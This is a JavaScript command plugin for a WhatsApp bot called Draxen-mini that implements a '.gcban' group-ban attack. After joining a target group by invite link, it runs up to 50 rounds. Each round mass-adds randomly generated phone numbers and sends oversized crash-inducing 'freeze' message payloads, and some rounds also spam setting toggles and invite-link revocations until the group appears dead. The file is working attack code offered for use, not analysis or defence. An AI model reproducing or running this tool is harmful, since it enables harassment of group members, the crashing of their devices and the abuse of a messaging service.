const { cmd } = require("../command");

// ᴅʀᴀxᴇɴ-ᴍɪɴɪ GC Ban
// Multi-vector attack — add spam + freeze + settings + invite
// Owner only. Accepts invite link or @g.us JID

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ─── Owner check ──────────────────────────────────────────────────────────
function checkOwner(conn, m) {
    const botNumber = String(conn?.user?.id || "").split(":")[0].replace(/\D/g, "");
    const senderNumber = String(m?.sender || m?.key?.participant || "").split(":")[0].replace(/\D/g, "");

    if (botNumber && senderNumber && botNumber === senderNumber) return true;

    try {
        const config = require("../config");
        const owners = [].concat(
            config?.owner || [],
            config?.owners || [],
            global?.owner || [],
            global?.owners || []
        ).map((n) => String(n).replace(/\D/g, ""));
        if (owners.includes(senderNumber)) return true;
    } catch {}

    return false;
}

// ─── Country pools ────────────────────────────────────────────────────────
const POOLS = [
    { p: "62",  min: 800000000,  max: 899999999  },
    { p: "1",   min: 2000000000, max: 9999999999 },
    { p: "91",  min: 7000000000, max: 9999999999 },
    { p: "55",  min: 1100000000, max: 9999999999 },
    { p: "234", min: 7000000000, max: 9999999999 },
    { p: "92",  min: 3000000000, max: 3999999999 },
    { p: "44",  min: 7000000000, max: 7999999999 },
    { p: "20",  min: 1000000000, max: 1299999999 },
    { p: "49",  min: 1500000000, max: 1799999999 },
    { p: "33",  min: 600000000,  max: 799999999  },
    { p: "7",   min: 9000000000, max: 9999999999 },
    { p: "86",  min: 1300000000, max: 1999999999 },
    { p: "81",  min: 7000000000, max: 9999999999 },
    { p: "82",  min: 1000000000, max: 1099999999 },
    { p: "966", min: 500000000,  max: 599999999  }
];

function fakeJid() {
    const c = POOLS[Math.floor(Math.random() * POOLS.length)];
    const n = Math.floor(c.min + Math.random() * (c.max - c.min + 1));
    return `${c.p}${n}@s.whatsapp.net`;
}

// ─── Resolve invite link → JID ────────────────────────────────────────────
async function resolveJid(conn, raw) {
    raw = String(raw || "").trim();
    if (raw.endsWith("@g.us")) return raw;
    let code = "";
    if (raw.includes("chat.whatsapp.com/")) {
        code = raw.split("chat.whatsapp.com/")[1]?.split("?")[0] || "";
    } else {
        code = raw.replace(/^https?:\/\//i, "").split("?")[0].trim();
    }
    if (!code) return null;
    try {
        const r = await conn.groupAcceptInvite(code);
        const jid = String(r ?? "").trim();
        return jid.endsWith("@g.us") ? jid : null;
    } catch { return null; }
}

// ─── Check if group is dead ───────────────────────────────────────────────
async function isDead(conn, jid) {
    try {
        const meta = await conn.groupMetadata(jid);
        return !meta?.participants?.length;
    } catch (e) {
        const m = String(e?.message || "").toLowerCase();
        const c = e?.output?.statusCode ?? e?.data?.output?.statusCode;
        return (
            c === 401 || c === 403 || c === 404 ||
            m.includes("forbidden") || m.includes("not-authorized") ||
            m.includes("item-not-found") || m.includes("gone") ||
            m.includes("not found") || m.includes("not a participant")
        );
    }
}

// ─── Attack 1: Bulk fake-number add spam ──────────────────────────────────
async function attackAdd(conn, jid, count) {
    const batch = [];
    for (let i = 0; i < count; i++) {
        batch.push(
            conn.groupParticipantsUpdate(jid, [fakeJid()], "add").catch(() => {})
        );
    }
    await Promise.allSettled(batch);
}

// ─── Attack 2: Freeze payloads ────────────────────────────────────────────
async function attackFreeze(conn, jid) {
    const payloads = [
        // Payload A — interactive message overflow (buttons as proper array)
        {
            interactiveMessage: {
                body: { text: "💀".repeat(2000) },
                nativeFlowMessage: {
                    buttons: Array.from({ length: 200 }, () => ({
                        name: "quick_reply",
                        buttonParamsJson: JSON.stringify({
                            display_text: "💀".repeat(2000),
                            id: "x".repeat(5000)
                        })
                    }))
                },
                contextInfo: { quotedMessage: { stickerPackMessage: {} } }
            }
        },
        // Payload B — extended text flood
        {
            extendedTextMessage: {
                text: "​".repeat(65535),
                contextInfo: {
                    quotedMessage: {
                        extendedTextMessage: { text: "💀".repeat(10000) }
                    }
                }
            }
        },
        // Payload C — group status overflow
        {
            groupStatusMessageV2: {
                message: {
                    interactiveMessage: {
                        body: { text: "💀".repeat(3000) },
                        nativeFlowMessage: {
                            buttons: Array.from({ length: 200 }, () => ({
                                name: "quick_reply",
                                buttonParamsJson: JSON.stringify({
                                    display_text: "💀".repeat(2000),
                                    id: "x".repeat(5000)
                                })
                            }))
                        },
                        contextInfo: { quotedMessage: { stickerPackMessage: {} } }
                    }
                }
            }
        }
    ];

    for (const payload of payloads) {
        await conn.relayMessage(jid, payload, {}).catch(() => {});
        await sleep(80);
    }
}

// ─── Attack 3: Settings toggle spam ───────────────────────────────────────
async function attackSettings(conn, jid) {
    const toggles = [
        () => conn.groupSettingUpdate(jid, "announcement").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "not_announcement").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "locked").catch(() => {}),
        () => conn.groupSettingUpdate(jid, "unlocked").catch(() => {})
    ];
    for (const t of toggles) {
        await t();
        await sleep(50);
    }
}

// ─── Attack 4: Invite link revoke spam ────────────────────────────────────
async function attackInvite(conn, jid) {
    for (let i = 0; i < 10; i++) {
        await conn.groupRevokeInvite(jid).catch(() => {});
        await sleep(60);
    }
}

// ─── Progress bar ─────────────────────────────────────────────────────────
function bar(done, total) {
    const pct = Math.round((done / total) * 100);
    const f = Math.round(pct / 10);
    return `${pct}% ${"█".repeat(f)}${"░".repeat(10 - f)}`;
}

// ─── Draxen status card ───────────────────────────────────────────────────
function statusCard(target, round, max, totalAdds, dead) {
    return [
        `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮`,
        ``,
        `💀 *ULTRA GC BAN*`,
        ``,
        `🎯 *Target:* ${target}`,
        `🔄 *Round:* ${round}/${max}`,
        `🔥 *Adds Fired:* ${totalAdds}`,
        `⚡ *Freeze Payloads:* ${round * 3}`,
        `⚙️ *Settings Toggles:* ${Math.floor(round / 3) * 4}`,
        `🔗 *Invite Revokes:* ${Math.floor(round / 5) * 10}`,
        `📊 *Progress:* ${bar(round, max)}`,
        `📌 *Status:* ${dead ? "✅ Group Dead" : "⏳ Running..."}`,
        ``,
        `© POWERED BY ᴅʀᴀxᴇɴ-ᴍɪɴɪ`
    ].join("\n");
}

function resultCard(target, round, totalAdds, dead) {
    return [
        `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮`,
        ``,
        dead ? `✅ *GROUP BANNED*` : `⚠️ *MAX ROUNDS REACHED*`,
        ``,
        `🎯 *Target:* ${target}`,
        `🔄 *Rounds:* ${round}`,
        `🔥 *Total Fake Adds:* ${totalAdds}`,
        `❄️ *Freeze Attacks:* ${round * 3}`,
        `⚙️ *Settings Attacks:* ${Math.floor(round / 3) * 4}`,
        `🔗 *Invite Revokes:* ${Math.floor(round / 5) * 10}`,
        ``,
        `© POWERED BY ᴅʀᴀxᴇɴ-ᴍɪɴɪ`
    ].join("\n");
}

// ══════════════════════════════════════════════════════════════════════════
// COMMAND — .gcban
// ══════════════════════════════════════════════════════════════════════════
cmd({
    pattern: "gcban",
    alias: ["gban", "groupban", "ban"],
    use: ".gcban <group_link or JID>",
    desc: "ULTRA GC BAN — multi-vector attack.",
    category: "owner",
    react: "💀",
    filename: __filename
}, async (conn, mek, m, { from, q, reply }) => {
    try {
        if (!checkOwner(conn, m)) return reply("❌ Owner only command.");
        if (!q) return reply("💀 Group link ya JID do!\nExample: .gcban https://chat.whatsapp.com/XXXXX");

        const targetJid = await resolveJid(conn, q);
        if (!targetJid) return reply("❌ Invalid group link ya JID.");

        const MAX_ROUNDS = 50;
        const ADDS_PER_ROUND = 100;
        const ROUND_DELAY = 150;

        let round = 0;
        let totalAdds = 0;
        let dead = false;

        // Init message
        const initMsg = await conn.sendMessage(from, {
            text: `╭─❖ ᴅʀᴀxᴇɴ-ᴍɪɴɪ ❖─╮\n\n💀 *ULTRA GC BAN INITIATED*\n\n🎯 Target: ${targetJid}\n⚡ Vectors: ADD + FREEZE + SETTINGS + INVITE\n🔄 Max Rounds: ${MAX_ROUNDS}\n\n⏳ Starting...`
        }, { quoted: mek });

        // Main attack loop
        while (!dead && round < MAX_ROUNDS) {
            round++;

            // Vector 1 — Add spam
            await attackAdd(conn, targetJid, ADDS_PER_ROUND);
            totalAdds += ADDS_PER_ROUND;

            // Vector 2 — Freeze
            await attackFreeze(conn, targetJid);

            // Vector 3 — Settings
            if (round % 3 === 0) await attackSettings(conn, targetJid);

            // Vector 4 — Invite
            if (round % 5 === 0) await attackInvite(conn, targetJid);

            // Dead check
            dead = await isDead(conn, targetJid);

            // Progress edit
            if (initMsg?.key && round % 2 === 0) {
                await conn.sendMessage(from, {
                    text: statusCard(targetJid, round, MAX_ROUNDS, totalAdds, dead),
                    edit: initMsg.key
                }).catch(() => {});
            }

            if (!dead) await sleep(ROUND_DELAY);
        }

        // Final report
        const finalText = resultCard(targetJid, round, totalAdds, dead);
        if (initMsg?.key) {
            await conn.sendMessage(from, { text: finalText, edit: initMsg.key }).catch(() => {});
        } else {
            reply(finalText);
        }

        await conn.sendMessage(from, {
            react: { text: dead ? '✅' : '💀', key: mek.key }
        }).catch(() => {});
    } catch (e) {
        console.error("DRAXEN GCBAN ERROR:", e.message);
        reply(`❌ Error: ${e.message}`);
    }
});